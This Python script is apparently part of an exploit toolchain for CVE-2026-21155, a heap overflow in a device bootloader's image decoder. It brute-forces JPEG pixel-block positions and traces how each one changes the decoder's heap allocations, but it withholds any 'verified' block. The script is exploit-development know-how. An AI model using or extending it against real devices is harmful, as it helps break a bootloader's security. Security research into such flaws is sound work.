#!/usr/bin/env python3
"""solve_block.py -- search for the 8x8 block that places the forged tail.

The problem
-----------
CVE-2026-21155 works by making S-Boot's image decoder allocate a chunk, then
overflow past it into a neighbouring chunk whose header the attacker controls.
Upstream places a calibrated 8x8 pixel block at a specific spot in the artwork so
that the *decoder's own* entropy decoding writes the bytes that corrupt that
neighbour.

Finding the block means: for a candidate block, run the real decoder and see
whether the allocation sequence and the bytes it writes match the requirement.
`tools/alloc_trace.py` already gives the first half -- the sequence the decoder
asks for, per input image.

What this solver does and does not do
-------------------------------------
It searches the block's *position* exhaustively and measures the effect on the
allocation sequence, which is cheap and exact. It cannot yet measure the
*content* effect (the bytes written), because the DCT/IDCT engine is not
modelled -- see docs/TRACES.md. So it reports which positions change the
sequence and how, and refuses to emit a block marked `verified` until a
content check exists.

That refusal is the whole point: `t815/forge.py` only accepts blocks marked
verified, and this solver will not mark anything verified on sequence evidence
alone. The two together cannot produce an unsafe image by accident.

Usage:
    python3 tools/solve_block.py --sboot sboot.bin --art logo.jpg
    python3 tools/solve_block.py --sboot sboot.bin --art logo.jpg --target-allocations 7
"""
from __future__ import annotations

import argparse
import hashlib
import io
import json
import subprocess
import sys
import tempfile
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
TRACER = ROOT / "tools" / "alloc_trace.py"

# Upstream's block sits at pixel (3200, 168) of a 1310x3208 canvas, i.e. row
# 3200 of 3208 -- the second-to-last block row. On the T815's 1536x2048 canvas
# the equivalent seam is the last full 8-pixel block row.
CANDIDATE_ROWS = (2032, 2040)
CANDIDATE_COLS = range(0, 1536, 8)


def trace(sboot: Path, image: bytes) -> dict:
    with tempfile.NamedTemporaryFile(suffix=".jpg", delete=False) as fh:
        fh.write(image)
        path = fh.name
    try:
        out = subprocess.run(
            [sys.executable, str(TRACER), "--sboot", str(sboot),
             "--mode", "decode", "--image", path],
            capture_output=True, text=True, timeout=300,
        )
        start = out.stdout.find("{")
        if start < 0:
            raise RuntimeError(f"tracer produced no JSON: {out.stderr[-400:]}")
        return json.loads(out.stdout[start:])
    finally:
        Path(path).unlink(missing_ok=True)


def sequence(doc: dict) -> list[int]:
    return [a["requested"] for a in doc.get("allocations", [])]


def make_candidate(art_bytes: bytes, row: int, col: int, rgb: tuple[int, int, int],
                   quality: int = 100, subsampling: int = 0) -> bytes:
    from PIL import Image
    im = Image.open(io.BytesIO(art_bytes)).convert("RGB")
    im.putpixel((col, row), rgb)
    out = io.BytesIO()
    im.save(out, format="JPEG", quality=quality, subsampling=subsampling)
    return out.getvalue()


def main() -> None:
    ap = argparse.ArgumentParser(description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--sboot", required=True, type=Path)
    ap.add_argument("--art", required=True, type=Path)
    ap.add_argument("--target-allocations", type=int, default=None,
                    help="keep only candidates whose allocation count equals this")
    ap.add_argument("--out", type=Path, default=ROOT / "docs" / "block-search.json")
    args = ap.parse_args()

    art = args.art.read_bytes()
    print("establishing the baseline", file=sys.stderr)
    base = trace(args.sboot, art)
    base_seq = sequence(base)
    print(f"  baseline: {len(base_seq)} allocations {[hex(x) for x in base_seq]}",
          file=sys.stderr)

    results = []
    total = len(CANDIDATE_ROWS) * len(CANDIDATE_COLS)
    done = 0
    for row in CANDIDATE_ROWS:
        for col in CANDIDATE_COLS:
            done += 1
            if done % 24 == 0:
                print(f"  {done}/{total}", file=sys.stderr)
            try:
                img = make_candidate(art, row, col, (0, 0, 0))
                doc = trace(args.sboot, img)
            except Exception as exc:  # noqa: BLE001
                results.append({"row": row, "col": col, "error": str(exc)[:120]})
                continue
            seq = sequence(doc)
            results.append({
                "row": row, "col": col,
                "allocations": len(seq),
                "sequence_sha": hashlib.sha256(
                    b",".join(str(s).encode() for s in seq)).hexdigest()[:16],
                "changed": seq != base_seq,
            })

    changed = [r for r in results if r.get("changed")]
    if args.target_allocations is not None:
        changed = [r for r in changed
                   if r.get("allocations") == args.target_allocations]

    doc = {
        "solver": "tools/solve_block.py",
        "target": "T815N0KOS2CTJ3",
        "baseline_sequence": base_seq,
        "candidates_tested": len(results),
        "positions_changing_sequence": len([r for r in results if r.get("changed")]),
        "kept": len(changed),
        "results": results,
        # Deliberately absent: a verified block. Sequence evidence alone cannot
        # certify the content effect; see the module docstring and TRACES.md.
        "verified": False,
        "why_not_verified": (
            "The DCT/IDCT engine is not modelled, so the bytes the decoder writes "
            "for a given block cannot yet be checked. Position search alone would "
            "pick a block that looks right and is not."
        ),
    }
    args.out.parent.mkdir(parents=True, exist_ok=True)
    args.out.write_text(json.dumps(doc, indent=2) + "\n")

    print(f"\n{len(results)} candidates tested, "
          f"{doc['positions_changing_sequence']} changed the allocation sequence")
    if changed:
        for r in changed[:10]:
            print(f"  row {r['row']} col {r['col']:4d} -> {r['allocations']} allocations")
    else:
        print("  none: a single dark pixel at these positions does not move the sequence")
        print("  next: sweep finer positions, or vary the block content once the")
        print("        IDCT engine is modelled")
    print(f"\nwritten {args.out}")
    print("NOT verified -- forge.py will refuse this file, by design.")


if __name__ == "__main__":
    main()
